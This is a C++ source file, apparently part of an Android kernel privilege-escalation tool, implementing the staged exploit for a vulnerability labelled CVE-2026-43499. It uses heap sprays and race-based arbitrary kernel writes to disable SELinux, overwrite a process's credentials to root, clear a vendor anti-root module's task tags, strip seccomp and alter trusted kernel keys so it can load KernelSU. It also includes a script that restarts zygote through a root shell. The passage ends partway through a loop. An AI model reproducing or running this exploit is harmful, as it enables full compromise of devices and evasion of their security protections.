/*
 * LSPrivilege — cve_2026_43499 backend procedure (Batch 4, D1=B).
 *
 * The setup stage, the W1-W3 step sequence and the shared write/retry
 * primitives moved out of the retired ExploitProcedure. The middleware policy
 * is a template parameter: route hooks are direct static calls on `Middleware`
 * (Batch 4 review P1-B), so the catalogued middleware each instantiate their
 * own backend code. The body is otherwise unchanged: same statements, same
 * order, same log text.
 */

#include "session/backend/cve_2026_43499_backend.hpp"

#include "attack/ops.hpp"
#include "common.h"
#include "kernel/target.h"
#include "kernelsnitch/utils.h"
#include "profile/macros.h"
#include "race/threads.hpp"
#include "route/route_api.hpp"
#include "route/route_middleware.hpp"
#include "route/route_policy.hpp"
#include "session/handoff_probe.hpp"
#include "session/victim_process.hpp"
#include "support/decls.hpp"
#include "support/fatal_error.hpp"
#include "support/run_state.hpp"

#include <unistd.h>
#include <fcntl.h>
#include <poll.h>

#include <array>
#include <cstdint>
#include <optional>
#include <string_view>
#include <utility>

namespace lsprivilege::session::backend {
    namespace {
        /* 4.14 W4: exploit-timer ms at which W1 verification finished. */
        double g_w1_done_ms = -1.0;

        /* Parent-driven post-W5 activation. The exploit parent itself is still
         * alive after W4/P; when the caller (App/driver) provides LSPRIVILEGE_KS,
         * fork it with stdin = our script pipe and stdout/stderr =
         * .auto_activate.log. The script finishes with ACT_DONE; the root shell
         * itself is independent of the local su client, so a hung client is
         * killed after ~8s without touching the device or the W5 result. */
        void run_parent_auto_activate() {
            static const char kAutoActivateLog[] = "/data/local/tmp/lspriv/.auto_activate.log";
            static const char kAutoActivateScript[] =
                    "/system/bin/stop zygote_secondary\n"
                    "/system/bin/stop zygote\n"
                    "sleep 2\n"
                    "/data/adb/ksud post-fs-data\n"
                    "sleep 1\n"
                    "/system/bin/start zygote\n"
                    "/system/bin/start zygote_secondary\n"
                    "sleep 1\n"
                    "/data/adb/ksud services\n"
                    "/data/adb/ksud boot-completed\n"
                    "echo ACT_DONE\n";
            const char *ks = getenv("LSPRIVILEGE_KS");
            if (ks == nullptr || ks[0] == '\0') {
                pr_info("[auto-activate] skipped (no LSPRIVILEGE_KS)\n");
                support::log_sync();
                return;
            }
            int pa[2] = {-1, -1};
            errno = 0;
            if (pipe(pa) != 0) {
                const int perr = errno;
                pr_warning("[auto-activate] pipe failed errno=%d\n", perr);
                support::log_sync();
                return;
            }
            errno = 0;
            const pid_t pid = fork();
            if (pid < 0) {
                const int ferr = errno;
                close(pa[0]);
                close(pa[1]);
                pr_warning("[auto-activate] fork failed errno=%d\n", ferr);
                support::log_sync();
                return;
            }
            if (pid == 0) {
                close(pa[1]);
                const int lfd = open(kAutoActivateLog, O_WRONLY | O_CREAT | O_TRUNC, 0644);
                if (lfd < 0) _exit(126);
                if (dup2(pa[0], STDIN_FILENO) != STDIN_FILENO) _exit(127);
                if (dup2(lfd, STDOUT_FILENO) != STDOUT_FILENO) _exit(127);
                if (dup2(lfd, STDERR_FILENO) != STDERR_FILENO) _exit(127);
                if (pa[0] > STDERR_FILENO) close(pa[0]);
                if (lfd > STDERR_FILENO) close(lfd);
                execl(ks, ks, "debug", "su", static_cast<char *>(nullptr));
                _exit(127);
            }
            close(pa[0]);
            pr_info("[auto-activate] started ks=%s\n", ks);
            support::log_sync();
            const size_t slen = sizeof(kAutoActivateScript) - 1;
            size_t off = 0;
            while (off < slen) {
                errno = 0;
                const ssize_t n = write(pa[1], kAutoActivateScript + off, slen - off);
                if (n > 0) {
                    off += static_cast<size_t>(n);
                    continue;
                }
                if (n < 0 && errno == EINTR) continue;
                break;
            }
            const int werr = (off == slen) ? 0 : errno;
            close(pa[1]);
            if (off != slen) {
                pr_warning("[auto-activate] script write short=%zu/%zu errno=%d\n", off, slen, werr);
                support::log_sync();
            }
            int st = 0;
            bool reaped = false;
            for (int i = 0; i < 80; i++) {
                const pid_t wr = waitpid(pid, &st, WNOHANG);
                if (wr == pid) {
                    reaped = true;
                    break;
                }
                if (wr < 0 && errno != EINTR) {
                    pr_warning("[auto-activate] waitpid failed errno=%d\n", errno);
                    support::log_sync();
                    return;
                }
                usleep(100000);
            }
            if (reaped) {
                if (WIFEXITED(st)) {
                    pr_info("[auto-activate] done exited rc=%d\n", WEXITSTATUS(st));
                } else if (WIFSIGNALED(st)) {
                    pr_info("[auto-activate] done signaled sig=%d\n", WTERMSIG(st));
                } else {
                    pr_info("[auto-activate] done status=0x%x\n", static_cast<unsigned>(st));
                }
            } else {
                (void) kill(pid, SIGKILL);
                while (waitpid(pid, &st, 0) < 0 && errno == EINTR) {}
                pr_warning("[auto-activate] timeout, client killed\n");
            }
            support::log_sync();
        }

        /* W4 verify: parent stays shell-domain; its own attr/current must
         * read again once initialized is restored. */
        int32_t verify_selinux_restored_stage(void *) {
            return attack::selinux_4_14_state_restored();
        }

        /* W5/keyring-stage helpers: bounded reads of the marker files produced by the
         * forked rooted-child runners (uid2000 parent, still inside allow-all when read). */
        ssize_t read_w5_file(const char *path, char *buf, size_t cap) {
            if (cap == 0) return -1;
            buf[0] = '\0';
            const int fd = open(path, O_RDONLY | O_CLOEXEC);
            if (fd < 0) return -1;
            errno = 0;
            const ssize_t n = read(fd, buf, cap - 1);
            const int re = errno;
            close(fd);
            if (n < 0) {
                buf[0] = '\0';
                errno = re;
                return -1;
            }
            buf[n] = '\0';
            for (ssize_t i = 0; i < n; i++) {
                if (buf[i] == '\n' || buf[i] == '\r' || buf[i] == '\t') buf[i] = ' ';
            }
            return n;
        }

        bool parse_bpfread_hval(const char *buf, uintptr_t *out) {
            const char *p = strstr(buf, "]=");
            if (p == nullptr) return false;
            p += 2;
            if (p[0] != '0' || (p[1] != 'x' && p[1] != 'X')) return false;
            errno = 0;
            char *end = nullptr;
            const unsigned long long v = strtoull(p + 2, &end, 16);
            if (errno != 0 || end == p + 2) return false;
            *out = static_cast<uintptr_t>(v);
            return true;
        }

        bool proc_modules_contains(const char *needle) {
            char buf[65536];
            const int fd = open("/proc/modules", O_RDONLY | O_CLOEXEC);
            if (fd < 0) return false;
            ssize_t total = 0;
            while (total < static_cast<ssize_t>(sizeof(buf) - 1)) {
                errno = 0;
                const ssize_t n = read(fd, buf + total, sizeof(buf) - 1 - static_cast<size_t>(total));
                if (n <= 0) break;
                total += n;
            }
            close(fd);
            if (total <= 0) return false;
            buf[total] = '\0';
            return strstr(buf, needle) != nullptr;
        }

        /* Shared write/retry sequence. */
        template <class M>
        Status retry_write_stage(
            ExploitSession &session,
            const char *stage,
            uintptr_t target,
            int32_t mode,
            uint32_t attempts,
            useconds_t settle_usec,
            write_stage_verify_fn verify,
            void *context,
            int32_t leaf,
            bool alias_target) {

            /* no attempt can move a target that is wrong by construction, and the
             * stage belongs in the log with the address rather than the route */
            if (!attack::in_valid_write_target(target)) {
                pr_warning("%s: target 0x%016zx is outside valid write targets (direct map/image), not attempting\n",
                           stage, target);
                return false;
            }

            auto request = memory::WriteRequest::make(target, static_cast<memory::WriteMode>(mode), leaf != 0);
            request.pre_shift_alias = alias_target;

            for (uint32_t attempt = 1; attempt <= attempts; attempt++) {
                pr_info("%s attempt %u/%u\n", stage, attempt, attempts);
                support::log_sync();

                /* the previous attempt's write can land after its verify read; check
                 * before paying for another heap spray */
                if (attempt > 1 && verify(context)) {
                    return true;
                }
                if (attempt == 1) {
                    attack::slab_drain();
                }
                pr_info("%s: pre-write setup done (attempt %u)\n", stage, attempt);
                support::log_sync();
                if (static_cast<memory::WriteMode>(mode) == memory::WriteMode::Credential) {
                    if (!M::w2_fast_repair_prebuild(session)) return false;
                }
                pr_info("%s: prebuild stage done; entering attack_write\n", stage);
                support::log_sync();
                Status routed = Cve2026_43499Policy::template attack_write<M>(session, request, stage);
                pr_info("%s: attack_write returned status=%d\n", stage, static_cast<int>(routed));
                support::log_sync();
                if (!routed) {
                    support::discard_prebuilt_page();
                    pr_warning("%s attempt %u route failed; backing off\n", stage, attempt);
                    usleep(100000);
                    continue;
                }
                if (static_cast<memory::WriteMode>(mode) == memory::WriteMode::Credential) {
                    /* Diagnostic (4.14 W2 bring-up): child state right after the
                     * main cred write, before the W2b init_cred+8 repair. */
                    if (context != nullptr) {
                        victim::log_child_proc_state(
                            static_cast<victim::w2_stage_context *>(context)->pipes,
                            "after-W2-main-write/before-W2b");
                    }
                    if (!M::w2_fast_repair_activate(session)) return false;
                }
                pr_info("%s: post-write stage done; verifying\n", stage);
                support::log_sync();
                if (settle_usec) usleep(settle_usec);
                if (verify(context)) return true;
                usleep(50000);
            }
            /* the last write can land after its verify read */
            return verify(context) != 0;
        }

        /* W3 chain retry: park the previous rooted child on its command pipe so the
         * late-load stage can still start a root shell from it. */
        void park_retry_child(ExploitSession &session, VictimChain &chain,
                              const uint32_t round, const uint32_t chain_rounds) {
            victim::VictimContext &pipes = session.victim;
            pr_warning("W3 chain retry %u/%u: parking rooted child\n",
                       round, chain_rounds);
            if (chain.child_alive && pipes.child() > 0) {
                write(pipes.cmd_write.get(), "P", 1);
                usleep(50000);
                session.parked_victim = pipes.release_child();
                session.parked_victim_cmd = std::move(pipes.cmd_write);
            } else {
                pipes.cmd_write.reset();
            }
            pipes.uid_read.reset();
            chain.child_alive = 1;
            chain.seccomp_ok = 0;
        }

        /* Spawn one victim, clear the vivo tag (when built) and write the credential.
         * Retry means the perf leak missed and the chain should respawn. */
        template <class M>
        VictimRound w2(ExploitSession &session, VictimChain &chain,
                       victim::w2_stage_context &w2_context,
                       uintptr_t &child_task) {
            victim::VictimContext &pipes = session.victim;
            int32_t &child_alive = chain.child_alive;

            const auto spawned = victim::spawn_victim(pipes);
            if (!spawned) {
                pr_warning("fork failed\n");
                return VictimRound::Failed;
            }
            child_task = spawned->task;
            attack::timer_mark("perf_find_task done");

            if (!child_task) {
                /* nothing rooted yet; safe to kill and burn a round */
                pr_warning("perf leak did not reproduce; retrying next round\n");
                const pid_t unrooted = pipes.release_child();
                if (unrooted > 0) {
                    kill(-unrooted, SIGKILL);
                    waitpid(unrooted, nullptr, 0);
                }

                child_alive = 0;
                pipes.cmd_write.reset();
                pipes.uid_read.reset();
                return VictimRound::Retry;
            }

            pr_info("child_pid=%d child_task=0x%016zx\n", pipes.child(), child_task);
            /* ------------------------------------------------------------------
         * vivo vr.ko anti-root per-task bypass (ported from root.c)
         * ------------------------------------------------------------------
         * Always compiled: the /proc/modules probe below decides at runtime
         * whether the writes run. The tag-B offset is overridable at build time
         * (profile/macros.h), not gated by a define.
         *
         * vr.ko tags every app-origin task at fork/clone time. When the task
         * later holds euid 0, the sys_exit tracepoint probe kills it. We must
         * strip the tag BEFORE W2 verify runs the child's getuid().
         *
         * This exploit primitive is 64-bit granular, so:
         *   – task+0x00 (thread_info.flags) covers tag A at +0x06 and also
         *     clears the syscall-tracepoint bit (0x400). This takes the task
         *     off the sys_exit slow-path immediately.
         *   – tag B is at +0x2c. We align down to 8 bytes (0x28) and zero the
         *     whole word. VERIFY ON-DEVICE that zeroing bytes 0x28-0x2f is
         *     safe on your 6.1.145 kernel; if not, comment out the tagB write.
         * ------------------------------------------------------------------ */
            support::run_state::enter("w2b");
            {
                static int32_t vr_needed = -1;
                if (vr_needed < 0) {
                    vr_needed = 1; /* /proc/modules unreadable: assume loaded */
                    if (FILE *m = fopen("/proc/modules", "r")) {
                        auto close_modules = lsprivilege::support::make_scope_exit(
                            [m]() noexcept { fclose(m); });
                        std::array<char, 256> mod{};
                        vr_needed = 0;
                        while (fgets(mod.data(), static_cast<int32_t>(mod.size()), m)) {
                            const std::string_view line(mod.data());
                            /* strncasecmp(mod, "vr", 2): a case-insensitive prefix,
                             * then the module-name separator. */
                            const bool vr_prefix =
                                    line.size() >= 2 &&
                                    (line[0] == 'v' || line[0] == 'V') &&
                                    (line[1] == 'r' || line[1] == 'R');
                            if (vr_prefix && line.size() > 2 &&
                                (line[2] == ' ' || line[2] == '_')) {
                                vr_needed = 1;
                                break;
                            }
                        }
                    }
                    pr_info("vr.ko %s\n", vr_needed
                            ? "loaded; clearing tags"
                            : "not loaded; skipping tag clear");
                }

                int32_t vr_ok = 1;
                if (vr_needed) {
                    /* 1) Clear thread_info.flags word (covers tag A + tracepoint bit) */
                    const memory::WriteRequest flags_request = memory::WriteRequest::make(
                        child_task + kernel::TASK_THREAD_INFO_FLAGS_OFF, memory::WriteMode::Zero, 1);
                    vr_ok &= Cve2026_43499Policy::template attack_write<M>(session, flags_request, "VR: flags+tagA");

                    /* 2) Clear tag B (64-bit aligned down). Belt-and-suspenders. */
                    if (vr_ok) {
                        uintptr_t tagb_align = (child_task + VR_TAG_B_OFF) & ~7ULL;
                        const memory::WriteRequest tagb_request =
                                memory::WriteRequest::make(tagb_align, memory::WriteMode::Zero, 1);
                        vr_ok &= Cve2026_43499Policy::template attack_write<M>(session, tagb_request, "VR: tagB");
                    }

                    if (vr_ok) {
                        pr_success("VR.ko per-task tags cleared\n");
                    } else {
                        pr_warning("VR.ko tag clear failed; child may be killed during W2 verify\n");
                    }
                }
            }
            support::run_state::complete("w2b");

            support::run_state::enter("w2a");
            Status got_root = retry_write_stage<M>(
                session, "W2: cred", child_task + lsprivilege::profile::task_cred_off(), 2,
                g_exploit_session.profile.w2_attempts(),
                g_exploit_session.profile.w2_settle_us(),
                victim::verify_w2_stage, &w2_context, 0, false);
            if (!got_root) {
                write(pipes.cmd_write.get(), "X", 1);
                pipes.cmd_write.reset();
                pipes.uid_read.reset();
                pr_warning("W2 failed after %u rounds\n",
                           g_exploit_session.profile.w2_attempts());
                waitpid(pipes.child(), nullptr, WNOHANG);
                return VictimRound::Failed;
            }
            support::run_state::complete("w2a");
            chain.ever_rooted = 1;
            /* rooted children never exit; chain failures park (P) */
            return VictimRound::Rooted;
        }

        /* Clear TIF_SECCOMP and seccomp.mode on the rooted child. Returns true when the
         * child probe reports a filter-free fork. */
        template <class M>
        bool w3(ExploitSession &session, VictimChain &chain,
                victim::w2_stage_context &w2_context,
                uintptr_t child_task) {
            victim::VictimContext &pipes = session.victim;
            int32_t &child_alive = chain.child_alive;
            int32_t &seccomp_ok = chain.seccomp_ok;

            /* W3: clear the child's seccomp filter for the independent root shell
         * (adb/shell skips). fork() re-arms TIF_SECCOMP while mode != 0, so mode
         * must be zeroed too; do both writes back-to-back with one probe
         * (real finit_module calls trip vendor root guards).
         * tcp stamps *(target) exactly, so aim straight at thread_info.flags
         * (task+0) / seccomp.mode; only the pselect fallback needs the comm
         * probe to tell [target] from [target+8]. */
            if (!attack::process_has_seccomp()) {
                pr_success("no app seccomp filter (adb/shell flow); skipping W3\n");
                seccomp_ok = 1;
                return true;
            }

            constexpr bool exact_target = M::w3_exact_target;
            victim::w3_stage_context w3_context = {
                .pipes = pipes,
                .leaf_to_target8 = !exact_target,
            };
            if (!exact_target) {
                support::run_state::enter("w3a");
                Status dir_ok = retry_write_stage<M>(
                    session, "W3-0: leaf dir", child_task + lsprivilege::profile::task_comm_off(), 1, 4, 50000,
                    victim::verify_leaf_dir_stage, &w3_context, 1, false);
                if (!dir_ok) {
                    /* U01/S14: upstream retires the child instead of guessing the leaf
                 * direction and blind-writing the task neighbour. Returning false
                 * hands control back to the W2/W3 chain, which parks this child and
                 * spawns a fresh one for the next round. */
                    pr_warning("W3 leaf direction probe failed; retiring child\n");
                    return false;
                }
                support::run_state::complete("w3a");
            } else {
                support::run_state::complete("w3a");
            }

            uintptr_t flags_target = w3_context.leaf_to_target8
                                         ? child_task - 8
                                         : child_task + kernel::TASK_THREAD_INFO_FLAGS_OFF;
            uintptr_t mode_target = w3_context.leaf_to_target8
                                        ? child_task + lsprivilege::profile::task_seccomp_off() - 8
                                        : child_task + lsprivilege::profile::task_seccomp_off();

            uint32_t w3_attempts = g_exploit_session.profile.w3_attempts();
            for (uint32_t attempt = 1; attempt <= w3_attempts; attempt++) {
                pr_info("W3: TIF_SECCOMP+mode attempt %u/%u\n", attempt, w3_attempts);
                if (attempt == 1) attack::slab_drain();
                support::run_state::enter("w3b");
                const memory::WriteRequest flags_request =
                        memory::WriteRequest::make(flags_target, memory::WriteMode::Zero, 1);
                Status routed = Cve2026_43499Policy::template attack_write<M>(session, flags_request, "W3: TIF_SECCOMP");
                if (!routed) {
                    pr_warning("W3 attempt %u route failed; backing off\n", attempt);
                    usleep(100000);
                    continue;
                }
                support::run_state::complete("w3b");
                usleep(g_exploit_session.profile.w3_settle_us());
                support::run_state::enter("w3c");
                const memory::WriteRequest mode_request =
                        memory::WriteRequest::make(mode_target, memory::WriteMode::Zero, 1);
                routed = Cve2026_43499Policy::template attack_write<M>(session, mode_request, "W3: seccomp mode");
                if (!routed) {
                    pr_warning("W3 attempt %d mode route failed; backing off\n", attempt);
                    usleep(100000);
                    continue;
                }
                support::run_state::complete("w3c");
                usleep(g_exploit_session.profile.w3_settle_us());
                int32_t st = 0;
                if (waitpid(pipes.child(), &st, WNOHANG) == pipes.child()) {
                    pr_warning("W3 lost the child (status=0x%x); chain will retry\n", st);
                    pipes.mark_child_exited();
                    child_alive = 0;
                    break;
                }
                if (victim::verify_seccomp_probe_stage(&w2_context)) {
                    seccomp_ok = 1;
                    break;
                }
                usleep(g_exploit_session.profile.w3_settle_us());
            }

            if (!seccomp_ok) {
                pr_warning("W3 seccomp clear failed; %s late-load will likely stay blocked\n",
                           config::runtime_config_snapshot().is_apatch() ? "apd" : "ksud");
                return false;
            }
            pr_success("child seccomp fully bypassed (forked workers run filter-free)\n");
            return true;
        }

        /* W1b: the non-resident multicast middleware repairs its private scratch
         * page before W2. The body stays here because it calls the shared write
         * primitive; whether it is needed is a capability of the middleware. */
        template <class M>
        bool w1_scratch_repair(ExploitSession &session) {
            if constexpr (!M::multicast) {
                return true;
            } else {
                const profile::MulticastWaiterLayout mcast = session.profile.multicast_layout();
                const uintptr_t w1_scratch_poison =
                        (session.heap.current.base) + mcast.buffer_size.value_or(0);
                /* 4.14 flood reclaim: prepare_kernel_page() never stores a reclaim
                 * socketpair (reclaim.fd stays -1,-1), so has_reclaim() is false and
                 * quarantine_reclaim_sockets() can only fail.  The flood path rebuilds
                 * the payload page from scratch on every attack_write (the old flood
                 * pairs are closed in release_predrain_pages() and the new skb payload
                 * is memset before being filled), so there is no resident scratch page
                 * to quarantine or repair here: skip W1b instead of failing the stage. */
                if (!session.heap.current.has_reclaim()) {
                    pr_info("W1b: no reclaim fd (4.14 flood one-shot page); skipping private scratch repair\n");
                    support::log_sync();
                    return true;
                }
                if (!support::quarantine_reclaim_sockets()) {
                    pr_warning("W1 scratch page quarantine failed\n");
                    return false;
                }
                int32_t repaired = 0;
                const uint32_t repair_attempts =
                        g_exploit_session.profile.w1_scratch_repair_attempts();
                for (uint32_t repair_try = 1; repair_try <= repair_attempts; repair_try++) {
                    pr_info("W1b: private scratch repair attempt %u/%u\n",
                            repair_try, repair_attempts);
                    const memory::WriteRequest scratch_repair = memory::WriteRequest::make(
                        w1_scratch_poison, memory::WriteMode::Zero, 1);
                    if (Cve2026_43499Policy::template attack_write<M>(
                            session, scratch_repair, "W1b: private scratch repair")) {
                        repaired = 1;
                        break;
                    }
                    usleep(50000);
                }
                if (repaired) {
                    pr_success("private scratch repaired; releasing quarantine\n");
                    support::release_quarantined_reclaim_sockets();
                    return true;
                }
                pr_warning("private scratch repair failed; keeping page quarantined\n");
                return false;
            }
        }

        /* Stage: W1 SELinux plus the middleware-specific scratch / resident repair. */
        template <class M>
        StageResult w1(ExploitSession &session) {
            /* W1: disable SELinux before task discovery. untrusted_app may not be able
         * to read enforce while it is still enforcing, so attempt W1 regardless. */
            Status selinux_ok = attack::check_selinux_off();
            if (!selinux_ok) {
                if (!attack::enforce_readable()) {
                    pr_warning("SELinux enforce unreadable; assuming enforcing and running W1\n");
                }
                if (!session.addresses.image_alias_enabled) {
                    attack::timer_mark("pre-W1 KASLR slide leak");
                    const uintptr_t kaslr_slide = attack::perf_leak_kernel_slide();
                    if (kaslr_slide != 0) {
                        session.addresses.enable_image_alias(kaslr_slide);
                        pr_success("[kaslr] image targets enabled slide=0x%016zx selinux_image=0x%016zx\n",
                                   kaslr_slide,
                                   session.addresses.data_alias(lsprivilege::profile::selinux_enforcing()));
                    } else {
                        pr_warning("[kaslr] perf slide leak failed; using memstart candidate selection\n");
                    }
                    support::log_sync();
                }
                attack::timer_mark("pre-W1 drain");
                uint32_t w1_attempts = g_exploit_session.profile.w1_attempts();
                if constexpr (M::multicast) {
                    /* a non-resident multicast write cannot safely retry a missed W1 */
                    w1_attempts = 1;
                }
                support::run_state::enter("w1a");
                /* 4.14 has no selinux_state.enforcing: W1 targets the
                 * selinux_state base and stores the leaf/zero payload (leaf=1)
                 * to clear initialized, disabled, checkreqprot and policycap. */
                const lsprivilege::profile::kernel_offsets *profile_values =
                        g_exploit_session.profile.values();
                const int32_t w1_leaf =
                        (profile_values && profile_values->meta.kernel_major == 4) ? 1 : 0;
                selinux_ok = retry_write_stage<M>(
                    session,
                    "W1: SELinux",
                    session.addresses.data_alias(lsprivilege::profile::selinux_enforcing()),
                    1, w1_attempts,
                    g_exploit_session.profile.w1_settle_us(),
                    victim::verify_selinux_stage, nullptr, w1_leaf, true);

                if (!selinux_ok) {
                    pr_warning("Write 1 failed\n");
                    return StageResult::Failed;
                }
                support::run_state::complete("w1a");
                /* [W1-STOP] Operator gate: stop right after a verified W1 hit so
                 * the cleared selinux_state can be inspected before W1b/W2/W3. */
                constexpr bool kStopAfterW1Hit = false;
                if (kStopAfterW1Hit) {
                    pr_success("[W1-HIT] selinux_state cleared and verify passed; stopping before W1b/W2/W3\n");
                    support::log_sync();
                    return StageResult::Done;
                }
                support::run_state::enter("w1b");
                if (!w1_scratch_repair<M>(session)) return StageResult::Failed;
                support::run_state::complete("w1b");
                attack::timer_mark("Write 1 complete");
                g_w1_done_ms = attack::timer_ms();
            } else {
                pr_success("SELinux already permissive\n");
                support::run_state::complete("w1a");
                support::run_state::complete("w1b");
            }
            return StageResult::Continue;
        }
    } // namespace

    /* Stage: process setup and profile installation. */
    StageResult Cve2026_43499Policy::run_setup(ExploitSession &session,
                                               const profile::kernel_offsets &decoded,
                                               const char *debug_dir, bool force_attack) {
        session.heap.init();
        support::disable_rseq_for_thread();
        kernel::set_unbuffer();
        signal(SIGPIPE, SIG_IGN);
        kernel::set_limit();
        route::reserve_standard_io();
        if (config::runtime_config_snapshot().init() != 0) {
            pr_error("runtime configuration failed errno=%d\n", errno);
            throw FatalError{};
        }
        if (debug_dir && debug_dir[0])
            config::runtime_config_snapshot().debug_dir = debug_dir;
        if (!session.profile.loaded())
            attack::install_profile(decoded);
        /* Robustness guard: running the attack where KernelSU already owns root
         * drives the re-enforce path that panics the kernel at the first PI
         * route, and the objective is already met. Bail out cleanly instead; a
         * cold boot clears the module for a real run. The forced test skips
         * this check on purpose and relies on the root script discarding the
         * child. */
        if (!force_attack && ksu_root_owned()) {
            pr_warning("%s already has root; skipping exploit "
                "(cold boot for a clean run, or enable the forced test)\n",
                config::runtime_config_snapshot().is_apatch() ? "APatch" : "KernelSU");
            return StageResult::Done;
        }
        attack::write_root_script();

        attack::apply_iomem_cache();
        support::log_startup_context();
        support::init_p0_profile();
        kernel::pin_to_core(static_cast<size_t>(config::runtime_config_snapshot().main_cpu));
        pr_info("main thread running on cpu=%d\n", sched_getcpu());

        /* Pre-open /proc/sys/vm before W1 with no CLOEXEC. The dirfd (and its
         * directory inode label) is inherited by the victim child and kept by
         * close_extra_fds_keep_pipes; child command D uses openat(dfd,
         * "drop_caches") so the window never walks /proc dir inodes. */
        if (!session.victim.drop_caches_dir.valid()) {
            errno = 0;
            const int dfd = open("/proc/sys/vm", O_RDONLY | O_DIRECTORY);
            const int dfe = errno;
            if (dfd >= 0) session.victim.drop_caches_dir.reset(dfd);
            pr_info("[W5] preopened /proc/sys/vm dirfd=%d errno=%d for child D openat drop_caches\n",
                    dfd, dfe);
        } else {
            pr_info("[W5] /proc/sys/vm dirfd already held fd=%d\n",
                    session.victim.drop_caches_dir.get());
        }
        attack::timer_reset();
        attack::timer_mark("exploit start");
        return StageResult::Continue;
    }

    /* One route write: middleware resident fast path, else heap spray + PI race.
     * Shared statement order; the middleware policy decides the resident step. */
    template <class M>
    Status Cve2026_43499Policy::attack_write(ExploitSession &session,
                                             const memory::WriteRequest &request,
                                             const char *desc) {
        pr_info("=== %s === target=0x%016zx mode=%d leaf=%d\n", desc,
                request.target, static_cast<int32_t>(request.mode),
                !request.preserve_child);
        if (!attack::in_valid_write_target(request.target)) {
            pr_warning("  target is outside valid write targets (direct map/image), not writing\n");
            return 0;
        }

        /* Both transports write *(target) := value through the erase left-only
         * relink: waiter words are {pc = value, right = 0, left = target} and
         * the node is RED so no color fixup runs. leaf=1 is the value=0 payload. */
        attack::timer_mark("  heap spray start");
        (session.heap.current.base) = support::prepare_good_kernel_page(request);
        if (!(session.heap.current.base)) {
            pr_warning("  heap spray failed\n");
            return 0;
        }

        attack::timer_mark("  heap spray done");
        Status routed = route::middleware::run_middleware_route(session, request);

        attack::timer_mark("  PI route done");
        if (!routed) {
            pr_warning("  PI route did not produce a verified write\n");
        }

        return routed;
    }

    template <class M>
    StageResult Cve2026_43499Policy::run(ExploitSession &session,
                                         const profile::kernel_offsets &decoded,
                                         const char *debug_dir, bool force_attack,
                                         VictimChain &chain) {
        switch (run_setup(session, decoded, debug_dir, force_attack)) {
            case StageResult::Failed:
                return StageResult::Failed;
            case StageResult::Done:
                return StageResult::Done;
            case StageResult::CleanSkip:
            case StageResult::CleanFailure:
                return StageResult::Failed;
            case StageResult::Continue:
                break;
        }
        switch (w1<M>(session)) {
            case StageResult::Failed:
                return StageResult::Failed;
            case StageResult::Done:
                return StageResult::Done;
            case StageResult::CleanSkip:
            case StageResult::CleanFailure:
                return StageResult::Failed;
            case StageResult::Continue:
                break;
        }

        /* W2+W3 as a retryable chain: a missed W3 write or probe can kill the
         * child, so respawn and redo. */
        attack::slab_drain();
        attack::timer_mark("pre-W2 drain");
        victim::w2_stage_context w2_context = {.pipes = session.victim};
        const uint32_t chain_rounds = g_exploit_session.profile.w3_chain_rounds();
        for (uint32_t round = 1; round <= chain_rounds; round++) {
            if (round > 1) park_retry_child(session, chain, round, chain_rounds);

            uintptr_t child_task = 0;
            const VictimRound rooted = w2<M>(session, chain, w2_context, child_task);
            if (rooted == VictimRound::Failed) return StageResult::Failed;
            if (rooted == VictimRound::Retry) continue;
            if (w3<M>(session, chain, w2_context, child_task)) break;
        }
        if (!chain.seccomp_ok) {
            pr_warning("W3 seccomp bypass failed after %u chain rounds; %s late-load will likely stay blocked\n",
                       chain_rounds,
                       config::runtime_config_snapshot().is_apatch() ? "apd" : "ksud");
        }
        /* 4.14 W4-era keyring pipeline (initialized==0 allow-all, NO domain switch):
         * 1) W2-rooted child forks a bpfread_abs runner (kernel SID, uid0 full caps,
         *    allow-all exec/open) reading builtin_trusted_keys through its direct-map
         *    image alias -> .hval; parent parses H.
         * 2) W5: parent value-writes key permission at H+0x90 (Zero leaf=0 preserve_child,
         *    right=page_base+0x100); opt-in page gate requires right bit18 (KEY_USR_WRITE).
         * 3) Parent sends K: child forks keyadd + insmod runner (.keyadd.log/.insmod.log,
         *    .ksu_ready=1 iff /proc/modules contains kernelsu) while still allow-all.
         * 4) W4 restores initialized exactly as before; parent sends P to park the original
         *    rooted child (keeps init_cred alive). No G, no root script; success returns
         *    Done so the frontend handoff is skipped entirely. */
        if (chain.ever_rooted && chain.child_alive &&
            g_exploit_session.profile.values() &&
            g_exploit_session.profile.values()->meta.kernel_major == 4) {
            victim::VictimContext &w5pipes = session.victim;
            static const char kHvalPath[] = "/data/local/tmp/lspriv/.hval";
            static const char kHvalErrPath[] = "/data/local/tmp/lspriv/.hval.err";
            static const char kKeyaddLogPath[] = "/data/local/tmp/lspriv/.keyadd.log";
            static const char kInsmodLogPath[] = "/data/local/tmp/lspriv/.insmod.log";
            static const char kKsuReadyPath[] = "/data/local/tmp/lspriv/.ksu_ready";
            static const char kKeysBeforePath[] = "/data/local/tmp/lspriv/.keys_before";
            static const char kSerialPath[] = "/data/local/tmp/lspriv/.serial";
            static const char kStaleW5Paths[][64] = {
                "/data/local/tmp/lspriv/.hval",
                "/data/local/tmp/lspriv/.hval.err",
                "/data/local/tmp/lspriv/.keyadd.log",
                "/data/local/tmp/lspriv/.insmod.log",
                "/data/local/tmp/lspriv/.ksu_ready",
                "/data/local/tmp/lspriv/.keys_before",
                "/data/local/tmp/lspriv/.serial",
            };
            for (const auto &sp : kStaleW5Paths) {
                errno = 0;
                const int ur = unlink(sp);
                pr_info("[W5] stale unlink %s ret=%d errno=%d\n", sp, ur, errno);
            }
            /* 0) W -> rooted child protects the external watcher from LMK while
             * still in the allow-all window (before B/Q/K/D; no ack expected). */
            if (w5pipes.cmd_write.valid()) {
                errno = 0;
                const ssize_t wsent = write(w5pipes.cmd_write.get(), "W", 1);
                const int wse = errno;
                pr_info("[W5] sent W protect watcher ret=%zd errno=%d\n", wsent, wse);
                support::log_sync();
                usleep(100000);
            }
            const uintptr_t btk_static = 0xffffff800b11dec0ULL;
            const uintptr_t btk_alias = session.addresses.data_alias(btk_static);
            pr_info("[W5] builtin_trusted_keys static=0x%016zx direct_alias=0x%016zx image_alias=%d (bpfread_abs single-arg absolute read)\n",
                    btk_static, btk_alias, session.addresses.image_alias_enabled ? 1 : 0);
            support::log_sync();

            /* 1) B -> rooted child forks bpfread_abs runner -> .hval */
            errno = 0;
            ssize_t bsent = -1;
            if (w5pipes.cmd_write.valid()) bsent = write(w5pipes.cmd_write.get(), "B", 1);
            const int bse = errno;
            char hbuf[256] = {};
            bool h_ok = false;
            uintptr_t h_addr = 0;
            const double h_t0 = attack::timer_ms();
            if (bsent == 1) {
                for (int i = 0; i < 300; i++) {
